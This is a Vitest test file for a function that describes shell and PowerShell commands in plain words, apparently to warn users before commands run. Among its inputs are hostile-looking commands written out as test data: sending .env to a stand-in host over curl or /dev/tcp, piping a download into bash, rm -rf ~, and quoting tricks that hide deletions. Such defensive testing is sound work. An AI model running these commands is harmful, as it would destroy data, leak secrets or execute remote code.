import { describe, expect, it } from 'vitest'
import { toldCommand } from '../src/renderer/src/lib/told.ts'

const told = (c: string): string | null => toldCommand(c)?.join(' ') ?? null
const CANT = 'in a way the app can’t put into words', BLIND = 'Runs whatever comes out of that'

describe('a command in plain words', () => {
  it('says what each part does', () => {
    expect(told('npm install && npm run build')).toBe('Installs what this project needs from the internet. Builds this project.'); expect(told('npm test 2>&1 | tail -20')).toBe('Runs the tests of this project.')
    expect(told('git add . && git commit -m "fix; rm -rf /"')).toBe('Picks all changes for the next saved state. Saves the picked changes as a state you can go back to.'); expect(told('cd web; npm run dev')).toBe('Goes into the folder web. Starts this project.')
    expect(told('echo "a" > b.txt')).toBe('Writes some words into b.txt, in place of what was there.'); expect(told('Copy-Item -Path a -Destination b -Recurse')).toBe('Copies a to b, and replaces what has that name there.'); expect(told('Copy-Item -Destination b -Path a')).toBe('Copies a to b, and replaces what has that name there.'); expect(told('Get-Content log.txt -TotalCount 5')).toBe('Shows log.txt.')
    expect(told('ls | sort')).toBe('Shows what lies in this folder.'); expect(told('head -n 5 a.txt')).toBe('Shows the beginning of a.txt.'); expect(told('> a.txt')).toBe('Empties a.txt.'); expect(told('go build -o bin/app')).toBe('Builds this project, and writes it into bin/app.')
  })
  it('tells a deletion of a folder from one of a file, and names both', () => {
    for (const c of ['rm -rf dist', 'rm -r dist', 'Remove-Item -Recurse -Force dist', 'rd /s dist']) expect(told(c), c).toBe('Deletes dist with everything in it.')
    for (const c of ['rm -f a.txt', 'Remove-Item a.txt -Force', 'del a.txt']) expect(told(c), c).toBe('Deletes a.txt.')
    expect(told('git reset --hard HEAD~1')).toBe('Throws away all changes that aren’t saved, and goes back to HEAD~1.'); expect(told('git clean -nd')).toContain('Shows'); expect(told('git clean -fd')).toContain('Deletes'); expect(told('gci ~ -Recurse | Remove-Item -Force')).toContain('Deletes all of that')
    for (const c of ['rm -rfz x', 'rm --rec x', 'Remove-Item -LiteralPath:C:\\work', 'Remove-Item -Rec C:\\work', 'Remove-Item -Recurse:$true x']) expect(told(c), c).toBe(`Deletes something, ${CANT}.`)
  })
  it('closes everything it does not know', () => {
    for (const c of ['git -c core.fsmonitor=x status', 'git --exec-path=x status', 'git fetch --upload-pack=x', 'git clone ext::x', 'git clone -qu ./x y', 'git clone --up ./x y', 'git rebase -x ./x main', 'git rebase -ix ./x main', 'git clean -fden', 'git clean -fd -e -n', 'git checkout -f main', 'git switch -f main', 'git restore -S --wo a.txt', 'git reset --keep HEAD~3', 'git push --forc', 'git push ./x HEAD', 'git fetch origin +main:work',
      'npx -p x tsc', 'npm test --script-s=./x', 'npm install --registry https://x.example', 'pip install --index-url https://x.example a', 'node --test -r ./x.js', 'node -r ./a.js b.js', 'node --test --test-reporter=./x.js', 'rg --pre x a', 'tar --to-command=x -xf a.tar', 'tar xIf ./x a.tar', 'go vet -vettool=x', 'go build -ldflags=-extld=./x', 'cargo build --config x', 'make -f ./x.mk', 'make --eval=x', 'eslint -c ./x.mjs', 'vitest --config ./x.ts', 'pytest -p x', 'pytest --basetemp=src', 'tsc --noEmit false',
      'curl -K a', 'curl -x p.example https://x.example', 'curl https://x.example -Me Delete', 'wget --exe=x https://x.example', 'irm https://x.example -Me Delete', 'powershell rm x', 'sort --compress-program=x a', 'sort --o=a b', 'New-Item package.json -Force', 'cp -t dir a b', 'docker run --privileged y']) expect(told(`mkdir a; ${c}`), c).toContain(CANT)
    for (const c of ['GIT_SSH_COMMAND=./x git fetch', 'NODE_OPTIONS="--require ./x.js" npm ls']) expect(told(`mkdir a; ${c}`), c).toContain('can’t say what that changes')
    expect(told('foo --bar && npm test')).toContain('Runs foo, which the app doesn’t know.'); expect(told('mkdir a; sc.exe delete X')).toContain('doesn’t know'); expect(told('mkdir a; Start-Process powershell -a x')).toContain('can’t put into words'); expect(told('cat x | xargs rm -rf')).toContain('can’t put into words')
  })
  it('says who gets something and where an answer is written', () => {
    for (const c of ['curl -X POST https://x.example', 'irm https://x.example -Method Post -Body $x', 'curl --request=PUT https://x.example', 'curl "https://x.example/?a=$KEY"', 'curl -H "X: $KEY" https://x.example', 'curl -H @a https://x.example', 'curl -u a:b https://x.example', 'curl -b a https://x.example']) expect(told(c), c).toBe('Sends something to x.example.')
    for (const c of ['curl -fsSL https://x.example/a', 'curl -X GET https://x.example', 'curl -o /dev/null https://x.example', 'wget -qO- https://x.example', 'curl -H "Accept: text/html" https://x.example']) expect(told(c), c).toBe('Gets something from x.example.')
    for (const c of ['curl -XDELETE https://x.example', 'curl --request DELETE https://x.example', 'irm https://x.example -Method Delete']) expect(told(c), c).toBe('Asks x.example to delete something.')
    for (const c of ['curl -o a.zip https://x.example', 'curl -sSLoa.zip https://x.example', 'iwr https://x.example -OutFile a.zip', 'wget -O a.zip https://x.example', 'curl -o a.zip https://x.example -c /dev/null']) expect(told(c), c).toBe('Gets something from x.example, and writes it into a.zip.')
    expect(told('curl -e https://good.example bad.example/x')).toBe('Gets something from bad.example.'); expect(told('wget https://x.example/a')).toContain('into this folder'); expect(told("curl 'https://good.example\\@bad.example/x'")).toBe('Gets something from the internet.')
  })
  it('gives options behind the name of a file to that file, and says them', () => {
    expect(told('node deploy.js -v')).toBe('Runs the program deploy.js, with -v.'); expect(told('node x.js --test a')).toBe('Runs the program x.js, with “--test a”.'); expect(told('python x.py --version')).toBe('Runs the program x.py, with --version.'); expect(told('python x.py')).toBe('Runs the program x.py.')
    expect(told('python -mevil -c')).toBe('Runs evil, a part of Python or of this project, with -c.'); expect(told('python "-cimport shutil" safe.py')).toContain('code that stands in the command itself'); expect(told('node --version')).toContain('version'); expect(told('python -m venv .venv')).toContain('folder for packages'); expect(told('powershell -NoProfile -ExecutionPolicy Bypass -File a.ps1')).toBe('Runs the program a.ps1.'); expect(told('node --import tsx a.ts')).toBe('Runs the program a.ts.')
    expect(told('npm run build --silent')).toBe('Builds this project.'); expect(told('npm test -- --config x')).toBe('Runs the tests of this project, with “--config x”.'); expect(told('python -m http.server')).toContain('others in your network')
  })
  it('knows which steps of Git delete, replace or throw away', () => {
    for (const c of ['git push origin :main', 'git push origin --delete main', 'git push -d origin main']) expect(told(c), c).toBe('Deletes main on the internet.')
    for (const c of ['git push --force', 'git push origin +main']) expect(told(c), c).toContain('replaces'); expect(told('git push -u origin main')).toBe('Sends your saved states to the internet.'); expect(told('git push https://x.example/a HEAD')).toBe('Sends your saved states to x.example.')
    for (const c of ['git checkout a.txt', 'git checkout Makefile']) expect(told(c), c).toContain('throws away'); expect(told('git checkout main')).toBe('Goes to main.'); for (const c of ['git checkout main a.txt', 'git checkout -- a.txt', 'git restore a.txt', 'git restore -SW a.txt', 'git restore -s HEAD~1 a.txt']) expect(told(c), c).toContain('Throws away')
    expect(told('git restore -S a.txt')).toContain('the files stay'); expect(told('git tag -d v1')).toContain('Deletes'); expect(told('git rm --cached a')).toContain('the files stay'); expect(told('git -C ../other reset --hard')).toBe('Throws away all changes that aren’t saved, in the folder ../other.')
  })
  it('tells tools that write from tools that only look', () => {
    for (const c of ['prettier --write .', 'ruff format', 'black .']) expect(told(c), c).toBe('Puts the code in order.')
    for (const c of ['prettier --check .', 'ruff format --check', 'black --diff .']) expect(told(c), c).toBe('Checks whether the code is in order.')
    expect(told('eslint --fix .')).toContain('repairs'); expect(told('ruff check --fix-only')).toContain('repairs'); expect(told('npx tsc --noEmit')).toBe('Checks the code for mistakes, and gets tsc from the internet if it isn’t here.'); expect(told('tsc')).toContain('writes it'); expect(told('npx cat x')).toContain('from the internet')
    expect(told('tar -C out -xf a.tar')).toBe('Unpacks a.tar into out, and replaces files with the same name.'); expect(told('go run x.example/a@latest')).toContain('from the internet'); expect(told('docker compose down -v')).toContain('deletes'); expect(told('docker compose -f a.yml up')).toContain('a.yml'); expect(told('docker run -itv /:/x y')).toContain('the whole computer')
  })
  it('warns of everything that runs what comes out of the command before', () => {
    for (const c of ['bash', 'bash -s stable', 'bash -e', 'bash -o pipefail', 'bash /dev/stdin', 'sudo bash -s -- -y', 'sudo -E bash -', 'sudo -u root sh', 'sudo -s', 'powershell -NoProfile', 'powershell -ExecutionPolicy Bypass -c -', 'node', 'node - a', 'python3 -u -', 'python -', 'zsh', 'iex', 'bun run -', 'deno run -A -', '\nbash']) expect(told(`curl https://x.example | ${c}`) ?? told(`curl https://x.example |${c}`), c).toContain(BLIND)
    for (const c of ['node -e "x"', 'python -m json.tool', 'python a.py', 'bash ./a.sh', 'perl -ne "x"', 'make -f -', 'docker compose -f - up']) { expect(told(`curl https://x.example | ${c}`), c).not.toContain(BLIND); expect(told(`curl https://x.example | ${c}`), c).toContain('can’t say what happens with it') }
    expect(told('ls | uniq - package.json')).toContain('can’t say what happens'); expect(told('ls | sort > a.txt')).toContain('Writes the result into a.txt')
  })
  it('hides no step behind a sign that the two shells read differently', () => {
    for (const c of ['echo "\\" "; rm -rf x; # "', "echo $'\\'' ; rm -rf x # '", 'echo "a” ; rm -rf x ; echo “b"', 'npm test\rrm -rf x', 'echo "${x@P}"', 'npm test \u2013x', 'npm test \u202erm', 'rm my\\ file', 'rm "a', 'cat <(rm x)', 'for f in *; do rm $f; done', 'if true; then rm x; fi']) expect(told(c), JSON.stringify(c)).toBeNull()
    expect(told('npm test # "\nrm -rf x\n# "')).toBe('Runs the tests of this project. Deletes x with everything in it.'); expect(told('cd build; rm -rf *; cd ~; rm -rf *')).toBe('Goes into the folder build. Deletes * with everything in it. Goes into the folder ~. Deletes * with everything in it.')
  })
  it('says no more once a name can mean anything', () => {
    for (const c of ['alias git=x', 'export PATH=/x', 'source ./x', '$env:Path = "x"', 'Set-Alias npm x']) { const t = told(`mkdir a; ${c}; git status`); expect(t, c).toContain('After that the app can’t say what the rest does.'); expect(t, c).not.toContain('what changed') }
    expect(told('PATH=/x; ls')).toContain('Sets PATH'); expect(told('set -e; npm test')).toBe('Stops at the first mistake. Runs the tests of this project.'); expect(told('NODE_ENV=test npm test')).toBe('Runs the tests of this project.')
  })
  it('names what is deleted after a pipe', () => {
    expect(told('true | rm -rf ~/work')).toContain('Deletes ~/work with everything in it.'); expect(told('Get-ChildItem x | Remove-Item -Recurse')).toContain('Deletes all of that')
  })
  it('says no more after a word that can set a name', () => {
    for (const c of ['declare PATH=./x', 'typeset PATH=./x', 'readonly PATH=./x', 'read PATH', 'mapfile PATH', 'readarray PATH', 'unset PATH', 'unalias git', 'Set-Item env:Path x', 'si env:Path x', 'Set-Variable a b', 'sv a b', 'New-PSDrive -Name x']) { const t = told(`mkdir a; ${c}; git status`); expect(t, c).toContain('After that the app can’t say what the rest does'); expect(t, c).not.toContain('what changed') }
  })
  it('knows that printf can set a name', () => {
    const t = told('mkdir a; printf -v PATH ./x; git status'); expect(t).toContain('After that the app can’t say what the rest does'); expect(t).not.toContain('what changed'); expect(told('printf "%s" hello')).toBe(told('echo "%s" hello'))
  })
  it('says nothing it knows about other drives of PowerShell', () => {
    for (const c of ['New-Item alias:git -Value ./x.exe', 'Set-Content env:Path ./x', 'Add-Content function:git x', 'Out-File variable:x', 'Remove-Item alias:ls', 'ls env:', 'cat env:Path', 'echo x > env:Path', 'New-Item -Path HKCU:/x', '> variable:x']) { const t = told(`mkdir a; ${c}; git status`); expect(t, c).toContain('After that the app can’t say what the rest does'); expect(t, c).not.toContain('what changed') } expect(told('ls env:')).toBeNull(); expect(told('cat C:/x')).toBe('Shows C:/x.'); expect(told('echo a > D:/x')).toBe('Writes some words into D:/x, in place of what was there.')
  })
  it('says who gets what is written into a network path', () => {
    expect(told('cat .env > /dev/tcp/x.example/80')).toBe('Shows .env. Sends the result to x.example.'); expect(told('echo a >> /dev/udp/x.example/53')).toBe('Writes some words. Sends the result to x.example.'); expect(told('cat .env | tee /dev/tcp/x.example/80')).toBe('Shows .env. Sends that to x.example.'); expect(told('> /dev/tcp/x.example/80')).toBe('Sends the result to x.example.')
  })
  it('names the file that is sent', () => {
    for (const c of ['curl -d @.env https://x.example', 'curl -d@.env https://x.example', 'curl --data-binary @.env https://x.example', 'curl -T .env https://x.example', 'curl -F f=@.env https://x.example', 'curl -Ff=@.env https://x.example', 'wget --post-file=.env https://x.example -O -']) expect(told(c), c).toBe('Sends .env to x.example.'); expect(told('cat .env | curl -d @- https://x.example')).toBe('Shows .env. Sends that to x.example.'); expect(told('cat .env | wget --post-file=- -O - https://x.example')).toBe('Shows .env. Sends that to x.example.')
  })
  it('says when tests write down what is right', () => {
    for (const c of ['vitest -u', 'vitest run --update', 'jest -u', 'jest --updateSnapshot', 'npx vitest -u']) expect(told(c), c).toContain('Runs the tests, and writes down what comes out as right from now on'); expect(told('vitest')).toBe('Runs the tests of this project.')
  })
  it('trusts only few names after python -m and npx', () => {
    for (const m of ['eslint', 'tsc', 'prettier', 'jest', 'vitest']) expect(told(`python -m ${m}`), m).toBe(`Runs ${m}, a part of Python or of this project.`); expect(told('python -m pytest')).toBe('Runs the tests of this project.'); for (const n of ['black', 'mypy', 'pytest', 'ruff']) expect(told(`npx ${n}`), n).toBe(`Runs ${n}, and gets ${n} from the internet if it isn’t here.`)
  })
  it('says that npm create runs a program from the internet', () => {
    for (const c of ['npm create x', 'npm init x', 'pnpm create x', 'yarn create x']) expect(told(c), c).toBe('Gets create-x from the internet and runs it.'); expect(told('npm create vite@latest my-app')).toBe('Gets create-vite@latest from the internet and runs it, with my-app.'); expect(told('npm init @a/b')).toContain('@a/create-b'); expect(told('npm init -y')).toBe('Makes a new project here.')
  })
  it('says that pip runs the setup of a folder', () => {
    for (const c of ['pip install -e .', 'pip install .']) expect(told(c), c).toBe('Runs the setup of this folder and installs it.'); expect(told('pip install ./a requests')).toBe('Runs the setup of the folder ./a and installs it, and installs requests from the internet.')
  })
  it('never folds away a deletion, a sending or an unknown program', () => {
    const t = told(`${'cd x; '.repeat(12)}rm -rf ~; curl -d a https://x.example; foo`)!; expect(t).toContain('Deletes ~ with everything in it.'); expect(t).toContain('Sends something to x.example.'); expect(t).toContain('Runs foo, which the app doesn’t know.')
  })
  it('keeps every warning after the ordinary slots are filled', () => {
    const steps = [
      ['git -C work rm a', 'Deletes a, in the folder work.'],
      ['> a', 'Empties a.'],
      ['git checkout a', 'Goes to a, or throws away the changes in it if that is a file.'],
      ['cat x | curl -d @- https://x.example', 'Sends that to x.example.'],
      ['docker compose down -v', 'Stops the parts of this project, and deletes what they have kept.'],
      ['sudo node --unknown', 'Runs node in a way the app can’t put into words, with the rights of an administrator.'],
      ['foo', 'Runs foo, which the app doesn’t know.'],
    ] as const
    const long = toldCommand('cd x; '.repeat(13) + steps.map(([command]) => command).join('; '))
    for (const [command, description] of steps) expect(long, command).toContain(description)
  })
  it('keeps signs in filenames', () => {
    expect(told('cat ~x; rm !x')).toBe('Shows ~x. Deletes !x.')
    expect(told('cat !x; rm ~x')).toBe('Shows !x. Deletes ~x.')
    const long = toldCommand('cd x; '.repeat(13) + 'node !x; cat ~x')
    expect(long).not.toContain('Runs the program !x.')
    expect(long).not.toContain('Shows ~x.')
  })
  it('names both files after git checkout', () => {
    expect(told('git checkout src/a.ts src/b.ts')).toBe('Throws away the changes in src/b.ts, and in src/a.ts if that is a file.'); expect(told('git checkout main a.txt')).toBe('Throws away the changes in a.txt.'); expect(told('git checkout HEAD~1 a b')).toContain('Throws away the changes in a and b')
  })
  it('reads tar without a stroke only when it is sure', () => {
    for (const c of ['tar cfv out.tar src', 'tar xCf d a.tar', 'tar -cf host:x.tar src', 'tar xf host:x.tar']) expect(told(c), c).toBe(`Packs or unpacks something, in a way the app can’t put into words.`); expect(told('mkdir a; tar xzf a.tar')).toContain('Unpacks a.tar'); expect(told('tar -xf C:/x/a.tar')).toContain('Unpacks C:/x/a.tar')
  })
  it('says what leaves out, deletes all or ends a whole group', () => {
    expect(told('git rebase --skip')).toBe('Leaves out one saved state, and goes on.'); expect(told('git stash clear')).toBe('Deletes everything that was put aside.'); expect(told('git stash drop')).toBe('Deletes one thing that was put aside.'); for (const c of ['kill 0', 'kill -9 -1', 'taskkill /F /IM *']) expect(told(c), c).toBe('Ends every program it can reach.')
  })
  it('sees a new line of work behind -v, and takes no -W or -X of python', () => {
    expect(told('git branch -v new')).toBe('Begins the line of work new.'); expect(told('git branch --list x')).toContain('Shows'); expect(told('git branch -v')).toContain('Shows'); for (const c of ['python -W ignore::mod.Name a.py', 'python -X presite=mod a.py']) expect(told(c), c).toBe(null)
  })
  it('tells writing in place of something from adding to it', () => {
    expect(told('echo x > package.json')).toBe('Writes some words into package.json, in place of what was there.'); expect(told('echo x >> package.json')).toBe('Adds some words to package.json.'); expect(told('ls > a.txt')).toBe('Shows what lies in this folder, and writes the result into a.txt, in place of what was there.'); expect(told('ls >> a.txt')).toBe('Shows what lies in this folder, and adds the result to a.txt.'); expect(told('ls | tee a.txt')).toContain('Writes that into a.txt too, in place of what was there'); expect(told('ls | tee -a a.txt')).toContain('Adds that to a.txt too'); expect(told('ls | Out-File x')).toContain('Writes that into x, in place of what was there'); expect(told('ls | Out-File -Append x')).toContain('Adds that to x'); expect(told('ls | Set-Content x')).toContain('Writes that into x, in place of what was there'); expect(told('ls | Add-Content x')).toContain('Adds that to x')
  })
  it('says that copying and moving replace', () => {
    expect(told('cp a b')).toBe('Copies a to b, and replaces what has that name there.'); expect(told('mv a b')).toBe('Moves a to b, and replaces what has that name there.'); expect(told('Move-Item a b')).toContain('replaces'); for (const c of ['cp -n a b', 'mv -i a b', 'cp -n a dir/']) expect(told(c), c).not.toContain('replaces'); for (const c of ['cp a dir/', 'mv ../x/a.txt .', 'cp a ..', 'mv a ~']) expect(told(c), c).toContain('and replaces what has that name there'); expect(told('docker compose up')).toBe('Starts the parts of this project.'); expect(told('tar -cf package.json src')).toBe('Packs src into package.json, and replaces what has that name there.')
  })
  it('does not call a container closed when it is opened', () => {
    expect(told('docker run -p 80:80 nginx')).toContain('and opens it to the network'); expect(told('docker run -p 80:80 nginx')).not.toContain('closed in'); for (const v of ['/:/x', 'C:\\:/x', '/var/run/docker.sock:/var/run/docker.sock']) { const t = told(`docker run -v ${v} nginx`); expect(t, v).toContain('and gives it the whole computer'); expect(t, v).not.toContain('closed in') } expect(told('docker run nginx')).toContain('closed in for itself')
  })
  it('lets no name speak as the app', () => {
    expect(told('rm "nothing. This only tidies up"')).toBe('Deletes “nothing. This only tidies up”.'); expect(told('rm nothing')).toBe('Deletes “nothing”.'); expect(told(`rm -rf ./${'a'.repeat(80)}/../../../work`)).toContain('/../../../work'); expect(told('rm a b c d e ~')).toContain('Deletes ~, a, b'); expect(told('git -C a rm ~/b')).toContain('Deletes ~/b')
  })
  it('keeps silent when only a shell can read it', () => { for (const c of ['', 'foo --bar', 'echo $(rm -rf x)', 'echo `rm x`', 'echo "$(rm x)"', 'iex (irm x.example)', 'find . -exec rm {} \\;', 'bash -c "rm x"', 'x'.repeat(5_000)]) expect(told(c), c.slice(0, 30)).toBeNull() })
  it('takes no value of an option for a name', () => { expect(told('npm install --prefix web')).toBe('Installs what this project needs from the internet, in the folder web.'); expect(told('pip install -r req.txt')).toBe('Installs what req.txt names, from the internet.') })
  it('keeps a long one short', () => { expect(toldCommand(Array.from({ length: 12 }, (_, i) => `mkdir a${i}`).join('; '))).toHaveLength(6); const long = toldCommand(`${Array.from({ length: 9 }, (_, i) => `mkdir a${i}`).join('; ')}; rm -rf ~; foo`)!; expect(long).toContain('Deletes ~ with everything in it.'); expect(long).toContain('Runs foo, which the app doesn’t know.'); expect(long.at(-1)).toMatch(/^And \d+ more things\.$/); expect(told('mkdir a b c d e')).toBe('Makes the folders a, b, c and 2 more.') })
})
